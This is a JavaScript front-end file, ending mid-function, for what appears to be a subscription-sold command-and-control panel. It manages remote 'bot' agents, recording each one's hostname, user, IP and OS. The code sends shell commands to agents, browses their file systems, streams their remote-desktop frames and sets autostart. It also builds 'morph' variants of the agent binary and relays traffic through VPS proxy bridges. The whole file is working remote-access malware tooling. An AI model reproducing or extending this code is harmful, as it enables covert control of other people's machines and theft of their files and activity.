            <span class="sub-days-wrap" title="${escHtml(t('grant_sub_days'))}">
              <input type="number" min="1" max="9999" class="sub-days-in" placeholder="${escHtml(t('sub_days_short'))}" aria-label="${escHtml(t('add_bot_subscription'))}">
              <button type="button" class="sub-days-btn" onclick="grantBotSubDays(${u.id}, this.previousElementSibling.value, this.previousElementSibling)">+</button>
            </span>
            ${u.role !== 'admin' ? `<button type="button" class="btn-del" onclick="deleteDashUser(${u.id}, '${escHtml(u.username)}')" aria-label="${escAttr(t('delete_confirm'))}">${btnDelIcon()}</button>` : ''}
            ${u.role !== 'admin' ? `<button onclick="resetDashPassword(${u.id},'${escHtml(u.username)}')">Pwd</button>` : ''}
          </div>
        </td>
      </tr>`;
    }).join('');
    initCustomSelects(document.getElementById('dashUsersBody'));
}
function setUserCreateMsg(txt, cls) {
    const el = document.getElementById('userCreateMsg');
    if (!el)
        return;
    el.textContent = txt;
    el.className = 'stream-msg ' + (cls || '');
}
async function createDashUser() {
    const fd = new FormData();
    fd.append('action', 'dash_user_create');
    fd.append('username', document.getElementById('newUserLogin').value.trim());
    fd.append('password', document.getElementById('newUserPass').value);
    fd.append('label', document.getElementById('newUserLabel').value.trim());
    fd.append('plan', document.getElementById('newUserPlan')?.value || '');
    fd.append('sub_days', document.getElementById('newUserSubDays')?.value.trim() || '');
    fd.append('bot_plan', document.getElementById('newUserBotPlan')?.value || '');
    fd.append('bot_sub_days', document.getElementById('newUserBotSubDays')?.value.trim() || '');
    fd.append('allowed_ip', document.getElementById('newUserIp')?.value.trim() || '');
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
        setUserCreateMsg(t('user_created'), 'ok');
        document.getElementById('newUserLogin').value = '';
        document.getElementById('newUserPass').value = '';
        document.getElementById('newUserLabel').value = '';
        document.getElementById('newUserIp').value = '';
        loadDashUsers();
    }
    else {
        setUserCreateMsg(data.error === 'username taken or db error' ? t('username_taken') : (data.error === 'invalid ip' ? t('invalid_ip') : (data.error || t('error'))), 'err');
    }
}
async function grantSub(userId, plan) {
    if (!plan)
        return;
    const fd = new FormData();
    fd.append('action', 'dash_grant_sub');
    fd.append('user_id', userId);
    fd.append('plan', plan);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok)
        loadDashUsers();
    else
        alert(data.error || t('error'));
}
async function grantSubDays(userId, days, inputEl) {
    days = parseInt(days, 10);
    if (!days || days < 1) {
        alert(t('invalid_days'));
        return;
    }
    const fd = new FormData();
    fd.append('action', 'dash_grant_sub');
    fd.append('user_id', userId);
    fd.append('days', String(days));
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
        if (inputEl)
            inputEl.value = '';
        loadDashUsers();
    }
    else {
        alert(data.error || t('error'));
    }
}
async function grantBotSub(userId, plan) {
    if (!plan)
        return;
    const fd = new FormData();
    fd.append('action', 'dash_grant_bot_sub');
    fd.append('user_id', userId);
    fd.append('plan', plan);
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok)
        loadDashUsers();
    else
        alert(data.error || t('error'));
}
async function grantBotSubDays(userId, days, inputEl) {
    days = parseInt(days, 10);
    if (!days || days < 1) {
        alert(t('invalid_days'));
        return;
    }
    const fd = new FormData();
    fd.append('action', 'dash_grant_bot_sub');
    fd.append('user_id', userId);
    fd.append('days', String(days));
    const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
    const data = await res.json();
    if (data.ok) {
        if (inputEl)
            inputEl.value = '';
        loadDashUsers();
    }
    else {
        alert(data.error || t('error'));
    }
}
// @ts-nocheck
function botsViewerCanUse() {
    return !!(window.IS_ADMIN || window._botsCanUse);
}
function setBotsCanUse(ok) {
    if (window.IS_ADMIN)
        ok = true;
    window._botsCanUse = !!ok;
    const banner = document.getElementById('botSubBanner');
    const card = document.getElementById('botPoolCard');
    const dex = document.getElementById('botDexCard');
    const tog = document.getElementById('botPoolToggle');
    const copyBtn = document.getElementById('botCopyBtn');
    const refBtn = document.getElementById('botRefreshBtn');
    const buildBtn = document.getElementById('botAgentBuildBtn');
    const dlBtn = document.getElementById('botAgentDownloadBtn');
    const dexUrl = document.getElementById('botDexUrl');
    const dexMap = document.getElementById('botDexMap');
    const dexBtn = document.getElementById('botDexBtn');
    const asOn = document.getElementById('botAsOnBtn');
    const asOff = document.getElementById('botAsOffBtn');
    const builds = document.getElementById('botBuildsBox');
    const bridge = document.getElementById('botBridgeCard');
    if (banner)
        banner.hidden = !!ok;
    if (card)
        card.classList.toggle('is-locked', !ok);
    if (dex)
        dex.classList.toggle('is-locked', !ok);
    if (builds)
        builds.classList.toggle('is-locked', !ok);
    if (bridge)
        bridge.classList.toggle('is-locked', !ok);
    [tog, copyBtn, refBtn, buildBtn, dexUrl, dexMap, dexBtn, asOn, asOff].forEach(el => { if (el)
        el.disabled = !ok; });
    if (dlBtn)
        dlBtn.disabled = !ok || !(window._botPool?.agent?.built);
}
let _botsPollTimer = null;
function startBotsPoll() {
    if (typeof dashTabIsWorks === 'function' && dashTabIsWorks('bots'))
        return;
    stopBotsPoll();
    _botsPollTimer = setInterval(() => {
        if (typeof dashTabIsWorks === 'function' && dashTabIsWorks('bots')) {
            stopBotsPoll();
            return;
        }
        if (document.getElementById('tab-bots')?.classList.contains('active'))
            loadBots(true);
        else
            stopBotsPoll();
    }, 3000);
}
function stopBotsPoll() {
    if (_botsPollTimer) {
        clearInterval(_botsPollTimer);
        _botsPollTimer = null;
    }
    stopBotVpsHealthPoll();
    stopBotRd(true);
}
async function readResJson(res) {
    const text = await res.text();
    if (!String(text || '').trim()) {
        throw new Error('empty');
    }
    try {
        return JSON.parse(text);
    }
    catch (_) {
        throw new Error('bad_json');
    }
}
async function loadBots(quiet, opts) {
    if (typeof dashTabIsWorks === 'function' && dashTabIsWorks('bots'))
        return;
    const grid = document.getElementById('botsGrid');
    if (!grid)
        return;
    if (window.IS_ADMIN) {
        setBotsCanUse(true);
    }
    try {
        const sel = window._botAgentId ? '&agent=' + encodeURIComponent(window._botAgentId) : '';
        const res = await fetch(`${STATS_API}?action=bots${sel}`, FETCH_OPTS);
        const data = await readResJson(res);
        if (!res.ok || data.error) {
            throw new Error(data.error || ('HTTP ' + res.status));
        }
        window._botPool = data.pool || null;
        const bp = (data.pool && data.pool.build_progress) || null;
        if (bp && +bp.running) {
            const ptag = bp.tag || window._botPendingBuild?.tag || 'build1';
            window._botPendingBuild = {
                tag: ptag,
                line: botBuildStepLabel(bp) || t('bots_agent_building'),
                pct: Math.max(4, parseInt(bp.pct, 10) || 4),
                startedAt: window._botPendingBuild?.startedAt || Date.now(),
            };
            const bar = document.getElementById('botAgentBar');
            if (bar) {
                bar.classList.remove('is-err', 'is-done');
                bar.classList.add('is-building');
            }
            const btn = document.getElementById('botAgentBuildBtn');
            if (btn) {
                btn.dataset.busy = '1';
                btn.disabled = true;
            }
            applyBotBuildProgress(bp);
            startBotBuildPoll();
        }
        else if (window._botPendingBuild && bp && +bp.done) {
            finishBotBuildUi(bp);
        }
        window._lastAgents = data.agents || [];
        window._botsCanUse = !!(data.can_use || window.IS_ADMIN);
        window._botDiscovery = data.discovery || null;
        const tok = String((data.pool || {}).token || '');
        if (window._botMorphPoolTok !== tok) {
            window._botMorphPoolTok = tok;
            const morphBox = document.getElementById('botMorphOpts');
            if (morphBox)
                morphBox.dataset.dirty = '';
        }
        setBotsCanUse(window._botsCanUse);
        if (!window._botDexMode)
            setBotDexMode('map');
        const can = botsViewerCanUse();
        if (!(opts && opts.jobsOnly)) {
            renderBotPool(data.pool || null, can);
            renderBotBridge(data.pool || null, data.discovery || null, can);
            renderBotAgents(data.agents || [], can);
        }
        window._lastJobs = data.jobs || [];
        if (window._botAgentId) {
            renderBotJobs(window._lastJobs);
            applyBotControlJobs(window._lastJobs);
        }
    }
    catch (e) {
        if (!quiet) {
            if (window.IS_ADMIN) {
                setBotsCanUse(true);
            }
            const detail = String(e && e.message ? e.message : e);
            grid.innerHTML = emptyStateHtml({
                title: t('error'),
                sub: detail && detail !== 'error' ? detail : t('error_load'),
            });
        }
    }
}
function formatBotAgentSize(n) {
    const b = +n || 0;
    if (b < 1024)
        return b + ' B';
    if (b < 1048576)
        return (b / 1024).toFixed(1) + ' KB';
    return (b / 1048576).toFixed(2) + ' MB';
}
function renderBotAgent(pool, canUse) {
    const statusEl = document.getElementById('botAgentStatus');
    const buildBtn = document.getElementById('botAgentBuildBtn');
    const dlBtn = document.getElementById('botAgentDownloadBtn');
    const tagEl = document.getElementById('botBuildTag');
    const bar = document.getElementById('botAgentBar');
    if (!pool || !canUse) {
        if (statusEl)
            statusEl.textContent = '';
        if (buildBtn)
            buildBtn.disabled = true;
        if (dlBtn)
            dlBtn.disabled = true;
        if (tagEl)
            tagEl.disabled = true;
        if (bar)
            bar.classList.add('is-locked');
        renderBotBuilds(null, false);
        return;
    }
    if (bar)
        bar.classList.remove('is-locked');
    const agent = pool.agent || {};
    const tc = agent.toolchain || {};
    if (tagEl) {
        tagEl.disabled = false;
        if (!tagEl.dataset.bound) {
            tagEl.dataset.bound = '1';
            tagEl.addEventListener('input', () => { tagEl.dataset.dirty = '1'; });
        }
        if (document.activeElement !== tagEl && tagEl.dataset.dirty !== '1') {
            tagEl.value = String(agent.tag || '');
        }
    }
    applyBotMorphUi(agent.morph || {}, true);
    fillBotHostSelect(document.getElementById('botBuildHost'), window._botBuildHostDefault || '');
    if (statusEl && (bar?.classList.contains('is-building') || bar?.classList.contains('is-err'))) {
    }
    else if (statusEl) {
        statusEl.textContent = '';
        if (+agent.built) {
            const liveSync = (window._botDiscovery?.sync_urls || [])[0] || '';
            const baked = agent.sync || '';
            const bridged = !!(window._botDiscovery?.bridge_host);
            if (liveSync && baked !== liveSync && (baked || bridged)) {
                statusEl.textContent = t('bots_agent_rebuild_bridge');
            }
        }
        else if (!tc.ready) {
            statusEl.textContent = t('bots_agent_err_toolchain');
        }
        else if (window._botDiscovery?.needs_vps) {
            statusEl.textContent = t('bots_agent_err_bridge');
        }
    }
    const needVps = !!window._botDiscovery?.needs_vps;
    if (buildBtn)
        buildBtn.disabled = !canUse || buildBtn.dataset.busy === '1' || !tc.ready || needVps;
    if (dlBtn)
        dlBtn.disabled = !canUse || !+agent.built;
    renderBotBuilds(pool, canUse);
    if (bar && !bar.classList.contains('is-building') && !bar.classList.contains('is-err')) {
        const track = document.getElementById('botBuildTrack');
        const lineEl = document.getElementById('botBuildLine');
        const fill = document.getElementById('botBuildFill');
        if (track)
            track.hidden = true;
        if (lineEl) {
            lineEl.hidden = true;
            lineEl.textContent = '';
        }
        if (fill)
            fill.style.width = '0%';
    }
}
function renderBotPool(pool, canUse) {
    const pathEl = document.getElementById('botPoolPath');
    const cmdEl = document.getElementById('botLaunchCmd');
    const tog = document.getElementById('botPoolToggle');
    const lab = document.getElementById('botPoolPowerLabel');
    if (!pool || !canUse) {
        if (pathEl)
            pathEl.textContent = '—';
        if (cmdEl)
            cmdEl.textContent = '—';
        if (tog)
            tog.checked = false;
        if (lab)
            lab.textContent = t('bots_off');
        renderBotAgent(null, false);
        return;
    }
    const on = +pool.enabled !== 0;
    if (pathEl)
        pathEl.textContent = '/bot/' + (pool.stream_path || '');
    if (cmdEl && cmdEl.textContent !== (pool.launch_command || '—')) {
        cmdEl.textContent = pool.launch_command || '—';
    }
    if (tog)
        tog.checked = on;
    if (lab)
        lab.textContent = on ? t('bots_on') : t('bots_off');
    window._botPool = pool;
    renderBotAgent(pool, canUse);
}
function botClaimedVps(discovery) {
    const d = discovery || {};
    const primary = String(d.bridge_host || '').trim();
    const seen = new Set();
    const rows = [];
    const add = (h) => {
        h = String(h || '').trim();
        if (!h)
            return;
        const k = h.toLowerCase();
        if (seen.has(k))
            return;
        seen.add(k);
        const hit = window._botVpsHealth?.[k] || window._botVpsHealth?.[h] || null;
        rows.push({
            host: h,
            primary: primary !== '' && k === primary.toLowerCase(),
            known: !!(hit && hit.ts),
            online: !!(hit && +hit.ok),
        });
    };
    add(primary);
    (d.discovery_proxy_ips || []).forEach(add);
    return rows;
}
function renderBotVpsList(discovery, canUse) {
    const box = document.getElementById('botBridgeVps');
    if (!box)
        return;
    if (!canUse) {
        box.innerHTML = `<div class="bot-vps-empty">${escHtml(t('bots_bridge_vps_empty'))}</div>`;
        return;
    }
    const rows = botClaimedVps(discovery);
    if (!rows.length) {
        box.innerHTML = `<div class="bot-vps-empty">${escHtml(t('bots_bridge_vps_empty'))}</div>`;
        return;
    }
    box.innerHTML = rows.map((r) => {
        const cls = !r.known ? ' is-wait' : (r.online ? ' is-on' : ' is-off');
        const st = !r.known ? t('bots_bridge_vps_wait') : (r.online ? t('bots_bridge_vps_on') : t('bots_bridge_vps_off'));
        return `<div class="bot-vps-row${cls}">
      <span class="bot-vps-dot" aria-hidden="true"></span>
      <span class="bot-vps-ip">${escHtml(r.host)}</span>
      <span class="bot-vps-st">${escHtml(st)}</span>
    </div>`;
    }).join('');
}
let _botVpsHealthTimer = null;
window._botVpsHealth = window._botVpsHealth || {};
function stopBotVpsHealthPoll() {
    if (_botVpsHealthTimer) {
        clearInterval(_botVpsHealthTimer);
        _botVpsHealthTimer = null;
    }
}
function startBotVpsHealthPoll() {
    if (_botVpsHealthTimer)
        return;
    pollBotVpsHealth();
    _botVpsHealthTimer = setInterval(() => { pollBotVpsHealth(); }, 15000);
}
async function pollBotVpsHealth() {
    const pool = window._botPool;
    if (!pool?.token)
        return;
    if (!document.getElementById('tab-bots')?.classList.contains('active'))
        return;
    try {
        const res = await fetch(`${STATS_API}?action=bot_vps_health&token=${encodeURIComponent(pool.token)}`, FETCH_OPTS);
        const data = await readResJson(res);
        if (!data.ok)
            return;
        const map = {};
        Object.entries(data.hosts || {}).forEach(([h, row]) => {
            map[String(h).toLowerCase()] = row;
            map[h] = row;
        });
        window._botVpsHealth = map;
        renderBotVpsList(window._botDiscovery, window._botsCanUse);
    }
    catch (_) { }
}
function renderBotBridge(pool, discovery, canUse) {
    const installEl = document.getElementById('botBridgeInstall');
    const statusEl = document.getElementById('botBridgeStatus');
    const installCopyBtn = document.getElementById('botBridgeInstallCopyBtn');
    window._botDiscovery = discovery || null;
    fillBotHostSelect(document.getElementById('botBuildHost'), window._botBuildHostDefault || '');
    if (!pool || !canUse) {
        if (installEl)
            installEl.textContent = '—';
        if (statusEl) {
            statusEl.textContent = '';
            statusEl.className = 'bot-bridge-status is-idle';
        }
        if (installCopyBtn)
            installCopyBtn.disabled = true;
        window._botBridgeText = '';
        window._botBridgeInstall = '';
        renderBotVpsList(null, false);
        return;
    }
    window._botBridgeText = discovery?.discovery_text || '';
    const inst = discovery?.install || {};
    const installCmd = inst.install_curl || inst.install_local || '';
    window._botBridgeInstall = installCmd;
    if (installEl)
        installEl.textContent = installCmd || '—';
    if (statusEl) {
        const loopback = !!+inst.loopback;
        statusEl.classList.remove('is-on', 'is-off', 'is-warn', 'is-idle');
        if (loopback) {
            statusEl.textContent = t('bots_bridge_status_loopback');
            statusEl.classList.add('is-warn');
        }
        else if (inst.missing_bridge) {
            statusEl.textContent = t('bots_bridge_status_no_domain');
            statusEl.classList.add('is-warn');
        }
        else {
            statusEl.textContent = '';
            statusEl.classList.add('is-idle');
        }
    }
    if (installCopyBtn)
        installCopyBtn.disabled = !installCmd;
    renderBotVpsList(discovery, true);
    startBotVpsHealthPoll();
}
async function copyBotBridgeInstall(btn) {
    const text = window._botBridgeInstall || '';
    if (!text)
        return;
    try {
        await navigator.clipboard.writeText(text);
        if (btn) {
            const prev = btn.textContent;
            btn.textContent = t('copied');
            setTimeout(() => { btn.textContent = prev; }, 1200);
        }
    }
    catch (_) { }
}
async function saveBotBridge(btn) {
    const pool = window._botPool;
    if (!pool?.token)
        return;
    const msg = document.getElementById('botBridgeMsg');
    if (msg) {
        msg.textContent = '';
        msg.className = 'bot-dex-msg';
    }
    const fd = new FormData();
    fd.append('action', 'bot_save_discovery');
    fd.append('token', pool.token);
    fd.append('discovery_paste_url', document.getElementById('botBridgePaste')?.value.trim() || '');
    fd.append('discovery_proxy_ips', document.getElementById('botBridgeProxies')?.value.trim() || '');
    if (btn)
        btn.disabled = true;
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await res.json();
        if (!data.ok) {
            const err = data.error === 'bad_ips' ? t('bots_bridge_err_ips') : (data.error || 'error');
            if (msg) {
                msg.textContent = err;
                msg.classList.add('err');
            }
            return;
        }
        if (data.launch_command) {
            pool.launch_command = data.launch_command;
            const cmdEl = document.getElementById('botLaunchCmd');
            if (cmdEl)
                cmdEl.textContent = data.launch_command;
        }
        renderBotBridge(pool, data.discovery || null, true);
        if (msg) {
            msg.textContent = t('bots_bridge_saved');
            msg.classList.add('ok');
        }
    }
    catch (e) {
        if (msg) {
            msg.textContent = String(e.message || e);
            msg.classList.add('err');
        }
    }
    finally {
        if (btn)
            btn.disabled = false;
    }
}
async function copyBotBridgeText(btn) {
    const text = window._botBridgeText || document.getElementById('botBridgePreview')?.textContent || '';
    if (!text || text === '—')
        return;
    try {
        await navigator.clipboard.writeText(text);
        if (btn) {
            const prev = btn.textContent;
            btn.textContent = t('copied');
            setTimeout(() => { btn.textContent = prev; }, 1200);
        }
    }
    catch (_) { }
}
function uniqueBotBuildTags(list) {
    const seen = new Set();
    const tags = [];
    (list || []).forEach((a) => {
        const tag = String(a.build_tag || '').trim();
        if (tag && !seen.has(tag)) {
            seen.add(tag);
            tags.push(tag);
        }
    });
    tags.sort((a, b) => a.localeCompare(b));
    return tags;
}
function renderBotTagFilters(list) {
    const el = document.getElementById('botTagFilters');
    if (!el)
        return;
    const tags = uniqueBotBuildTags(list);
    if (!tags.length) {
        el.hidden = true;
        el.innerHTML = '';
        window._botBuildFilter = '';
        return;
    }
    if (window._botBuildFilter && !tags.includes(window._botBuildFilter)) {
        window._botBuildFilter = '';
    }
    const active = window._botBuildFilter || '';
    const chip = (val, label, on) => `<button type="button" class="bot-tag-chip${on ? ' is-on' : ''}" data-tag="${escAttr(val)}" onclick="filterBotsByTag('${escAttr(val)}')">${escHtml(label)}</button>`;
    el.hidden = false;
    el.innerHTML = chip('', t('bots_tag_all'), !active) + tags.map((tag) => chip(tag, tag, tag === active)).join('');
}
function filterBotsByTag(tag) {
    window._botBuildFilter = String(tag || '');
    renderBotAgents(window._lastAgents || [], window._botsCanUse);
}
function sortBotAgentsStable(list) {
    return (list || []).slice().sort((a, b) => {
        const c = String(a.created_at || '').localeCompare(String(b.created_at || ''));
        return c || String(a.id || '').localeCompare(String(b.id || ''));
    });
}
function botCountForTag(tag) {
    const t = String(tag || '');
    let n = 0;
    let on = 0;
    for (const a of (window._lastAgents || [])) {
        if (String(a.build_tag || '') === t) {
            n += 1;
            if (+a.online === 1)
                on += 1;
        }
    }
    return { n, on };
}
function botAgentDisplayName(a) {
    const id = String(a?.id || '');
    const shortId = id.length > 6 ? id.slice(-6) : id;
    return (a?.hostname || 'bot') + (a?.username ? ' · ' + a.username : '') + (shortId ? ' · #' + shortId : '');
}
function botCardHtml(a, num) {
    const id = String(a.id || '');
    const on = +a.online === 1;
    const name = botAgentDisplayName(a);
    const active = id === (window._botAgentId || '');
    const as = +a.autostart === 1;
    const tag = String(a.build_tag || '');
    const flag = String(a.flag || '');
    const note = String(a.note || '');
    const flagTitle = flag === 'file' ? t('bots_flag_file') : (flag === 'wait' ? t('bots_flag_wait') : t('bots_flag_none'));
    return `
      <div class="bot-card ${on ? 'is-on' : 'is-off'}${active ? ' is-selected' : ''}${flag ? ' has-flag-' + escAttr(flag) : ''}" data-agent="${escAttr(id)}" onclick="selectBotAgent('${escAttr(id)}')">
        <div class="bot-card-top">
          <span class="bot-card-num">${num}</span>
          <div class="bot-card-id">
            <div class="bot-card-name">${escHtml(name)}${tag ? `<span class="bot-build-tag">${escHtml(tag)}</span>` : ''}</div>
            <div class="bot-card-path">${escHtml(a.ip || '—')} · ${escHtml(a.os || '')}</div>
          </div>
          <div class="bot-card-meta">
            <button type="button" class="bot-flag-btn${flag ? ' is-' + escAttr(flag) : ''}" title="${escAttr(flagTitle)}" onclick="event.stopPropagation();toggleBotFlag('${escAttr(id)}')">${flag === 'file' ? '✓' : (flag === 'wait' ? '…' : '○')}</button>
            <button type="button" class="bot-as-tag${as ? ' is-on' : ''}" title="${escAttr(as ? t('bots_as_off') : t('bots_as_on'))}" onclick="event.stopPropagation();runBotAutostart(${as ? 'true' : 'false'}, '${escAttr(id)}')">${escHtml(t('bots_as_badge'))}</button>
            <span class="bot-dot ${on ? 'is-on' : ''}">${escHtml(on ? t('bots_online') : t('bots_offline'))}</span>
            <button type="button" class="btn-del" onclick="event.stopPropagation();deleteBotAgent('${escAttr(id)}', '${escAttr(name)}')" aria-label="${escAttr(t('delete_confirm'))}">${btnDelIcon()}</button>
          </div>
        </div>
        <input type="text" class="bot-note" maxlength="240" placeholder="${escAttr(t('bots_note_ph'))}" value="${escAttr(note)}" onclick="event.stopPropagation()" onkeydown="event.stopPropagation()" onblur="saveBotNote('${escAttr(id)}', this)">
      </div>`;
}
function patchBotCard(el, a, num) {
    const on = +a.online === 1;
    const active = String(a.id || '') === (window._botAgentId || '');
    const flag = String(a.flag || '');
    el.classList.toggle('is-on', on);
    el.classList.toggle('is-off', !on);
    el.classList.toggle('is-selected', active);
    el.classList.toggle('has-flag-file', flag === 'file');
    el.classList.toggle('has-flag-wait', flag === 'wait');
    const numEl = el.querySelector('.bot-card-num');
    if (numEl)
        numEl.textContent = String(num);
    const nameEl = el.querySelector('.bot-card-name');
    if (nameEl) {
        const tag = String(a.build_tag || '');
        nameEl.innerHTML = escHtml(botAgentDisplayName(a)) + (tag ? `<span class="bot-build-tag">${escHtml(tag)}</span>` : '');
    }
    const pathEl = el.querySelector('.bot-card-path');
    if (pathEl)
        pathEl.textContent = (a.ip || '—') + ' · ' + (a.os || '');
    const flagBtn = el.querySelector('.bot-flag-btn');
    if (flagBtn) {
        flagBtn.className = 'bot-flag-btn' + (flag ? ' is-' + flag : '');
        flagBtn.textContent = flag === 'file' ? '✓' : (flag === 'wait' ? '…' : '○');
        flagBtn.title = flag === 'file' ? t('bots_flag_file') : (flag === 'wait' ? t('bots_flag_wait') : t('bots_flag_none'));
    }
    const asBtn = el.querySelector('.bot-as-tag');
    if (asBtn)
        asBtn.classList.toggle('is-on', +a.autostart === 1);
    const dot = el.querySelector('.bot-dot');
    if (dot) {
        dot.classList.toggle('is-on', on);
        dot.textContent = on ? t('bots_online') : t('bots_offline');
    }
    const noteEl = el.querySelector('.bot-note');
    if (noteEl && document.activeElement !== noteEl && noteEl.value !== String(a.note || '')) {
        noteEl.value = String(a.note || '');
    }
}
function renderBotAgents(list, canUse) {
    const grid = document.getElementById('botsGrid');
    const cnt = document.getElementById('cntBots');
    const sorted = sortBotAgentsStable(list);
    if (cnt)
        cnt.textContent = sorted.length;
    if (!grid)
        return;
    renderBotTagFilters(sorted);
    if (!sorted.length) {
        grid.innerHTML = emptyStateHtml({
            title: canUse ? t('bots_empty') : t('bots_no_sub'),
            sub: canUse ? t('bots_empty_sub') : t('bots_no_sub_sub'),
            icon: '<svg viewBox="0 0 24 24"><polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/></svg>',
        });
        grid.dataset.sig = '';
        if (!window._botAgentId)
            setBotTermIdle();
        return;
    }
    const filter = window._botBuildFilter || '';
    const shown = filter ? sorted.filter((a) => String(a.build_tag || '') === filter) : sorted;
    const sel = window._botAgentId || '';
    if (sel && !sorted.some(a => String(a.id) === sel)) {
        window._botAgentId = '';
        setBotTermIdle();
    }
    if (!shown.length) {
        grid.innerHTML = emptyStateHtml({
            title: canUse ? t('bots_empty') : t('bots_no_sub'),
            sub: canUse ? t('bots_empty_sub') : t('bots_no_sub_sub'),
            icon: '<svg viewBox="0 0 24 24"><polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/></svg>',
        });
        grid.dataset.sig = '';
        return;
    }
    const ids = shown.map((a) => String(a.id || ''));
    const have = [...grid.querySelectorAll('.bot-card')];
    const cur = have.map((el) => el.getAttribute('data-agent') || '');
    const typing = document.activeElement?.classList?.contains('bot-note');
    if (have.length === ids.length && cur.every((id, i) => id === ids[i])) {
        have.forEach((el, i) => patchBotCard(el, shown[i], i + 1));
        grid.dataset.sig = ids.join(',');
        return;
    }
    if (typing)
        return;
    grid.innerHTML = shown.map((a, i) => botCardHtml(a, i + 1)).join('');
    grid.dataset.sig = ids.join(',');
}
function isBotCtlCmd(cmd) {
    const s = String(cmd || '').trim();
    return s.startsWith('{');
}
function parseBotCtl(cmd) {
    try {
        return JSON.parse(String(cmd || ''));
    }
    catch (_) {
        return null;
    }
}
function setBotTermIdle() {
    const head = document.getElementById('botTermHead');
    const log = document.getElementById('botTermLog');
    const inp = document.getElementById('botTermInput');
    if (head)
        head.textContent = t('bots_term_idle');
    if (log)
        log.textContent = '';
    if (inp) {
        inp.value = '';
        inp.disabled = true;
    }
    window._botFsPath = '';
    window._botRdMeta = null;
    stopBotRd(true);
    const pathEl = document.getElementById('botFsPath');
    const list = document.getElementById('botFsList');
    if (pathEl) {
        pathEl.value = '';
        pathEl.disabled = true;
    }
    if (list)
        list.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_term_idle'))}</div>`;
    const crumbs = document.getElementById('botFsCrumbs');
    if (crumbs)
        crumbs.innerHTML = '';
    ['botFsUp', 'botFsRefresh', 'botRdToggle', 'botRdFs'].forEach(id => {
        const el = document.getElementById(id);
        if (el)
            el.disabled = true;
    });
}
function selectBotAgent(id) {
    window._botAgentId = id;
    const row = (window._lastAgents || []).find(x => String(x.id) === String(id));
    const head = document.getElementById('botTermHead');
    const inp = document.getElementById('botTermInput');
    const name = row ? ((row.hostname || 'bot') + (row.username ? ' · ' + row.username : '')) : id;
    if (head)
        head.textContent = name + (+row?.online ? ' · ' + t('bots_online') : ' · ' + t('bots_offline'));
    if (inp) {
        inp.disabled = !window._botsCanUse;
        inp.focus();
    }
    document.querySelectorAll('#botsGrid .bot-card').forEach(c => {
        c.classList.toggle('is-selected', c.getAttribute('data-agent') === id);
    });
    const can = !!window._botsCanUse;
    const pathEl = document.getElementById('botFsPath');
    if (pathEl)
        pathEl.disabled = !can;
    ['botFsUp', 'botFsRefresh', 'botRdToggle', 'botRdFs'].forEach(tid => {
        const el = document.getElementById(tid);
        if (el)
            el.disabled = !can;
    });
    const fsList = document.getElementById('botFsList');
    if (fsList) {
        fsList.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_fs_wait'))}</div>`;
    }
    botFsReload();
    loadBots(true, { jobsOnly: true });
}
function renderBotJobs(jobs) {
    const log = document.getElementById('botTermLog');
    if (!log)
        return;
    const atBottom = log.scrollHeight - log.scrollTop - log.clientHeight < 40;
    const shell = (jobs || []).filter(j => !isBotCtlCmd(j.command));
    log.textContent = shell.map(j => {
        const cmd = String(j.command || '');
        const st = String(j.status || '');
        let block = '> ' + cmd + '\n';
        if (st === 'done')
            block += (j.output || '') + (String(j.output || '').endsWith('\n') ? '' : '\n');
        else if (st === 'run' || st === 'pending')
            block += '…\n';
        return block;
    }).join('\n');
    if (atBottom)
        log.scrollTop = log.scrollHeight;
}
function switchBotPane(name, btn) {
    window._botPane = name;
    document.querySelectorAll('.bot-session-tab').forEach(el => {
        el.classList.toggle('is-on', el.getAttribute('data-pane') === name);
    });
    document.querySelectorAll('.bot-pane').forEach(el => {
        el.classList.toggle('is-on', el.getAttribute('data-pane') === name);
    });
    if (name === 'fs' && window._botAgentId)
        botFsReload();
    if (name !== 'rd')
        stopBotRd(true);
    if (btn)
        btn.blur();
}
async function sendBotCtl(payload) {
    const aid = window._botAgentId;
    if (!aid || !window._botsCanUse)
        return false;
    const fd = new FormData();
    fd.append('action', 'bot_exec');
    fd.append('agent', aid);
    fd.append('command', JSON.stringify(payload));
    try {
        const res = await fetch(STATS_API, { method: 'POST', body: fd, ...FETCH_OPTS });
        const data = await readResJson(res);
        if (!data.ok)
            return false;
        loadBots(true);
        return true;
    }
    catch (_) {
        return false;
    }
}
function botCtlPending(op) {
    return (window._lastJobs || []).some(j => {
        if (j.status !== 'pending' && j.status !== 'run')
            return false;
        const c = parseBotCtl(j.command);
        return c && c.op === op;
    });
}
function applyBotControlJobs(jobs) {
    const done = (jobs || []).filter(j => j.status === 'done' && isBotCtlCmd(j.command));
    let listed = false;
    for (let i = done.length - 1; i >= 0; i--) {
        const cmd = parseBotCtl(done[i].command);
        let out = null;
        try {
            out = JSON.parse(String(done[i].output || ''));
        }
        catch (_) {
            continue;
        }
        if (!cmd || !out)
            continue;
        if (cmd.op === 'fs.list' && out.op === 'fs.list') {
            renderBotFs(out);
            listed = true;
            break;
        }
    }
    if (!listed && window._botAgentId) {
        const pendingFs = (jobs || []).some(j => {
            if (j.status !== 'pending' && j.status !== 'run')
                return false;
            const c = parseBotCtl(j.command);
            return c && c.op === 'fs.list';
        });
        const list = document.getElementById('botFsList');
        if (pendingFs && list && !list.querySelector('.bot-fs-row')) {
            list.innerHTML = `<div class="bot-fs-idle">${escHtml(t('bots_fs_wait'))}</div>`;
        }
    }
    for (let i = done.length - 1; i >= 0; i--) {
        const cmd = parseBotCtl(done[i].command);
        let out = null;
        try {
            out = JSON.parse(String(done[i].output || ''));
        }
        catch (_) {
            continue;
        }
        if (cmd && cmd.op === 'rd.frame' && out && out.op === 'rd.frame') {
            renderBotRd(out);
            break;
        }
    }
    applyBotDropJobs(done);
}
function setBotDexMode(mode) {
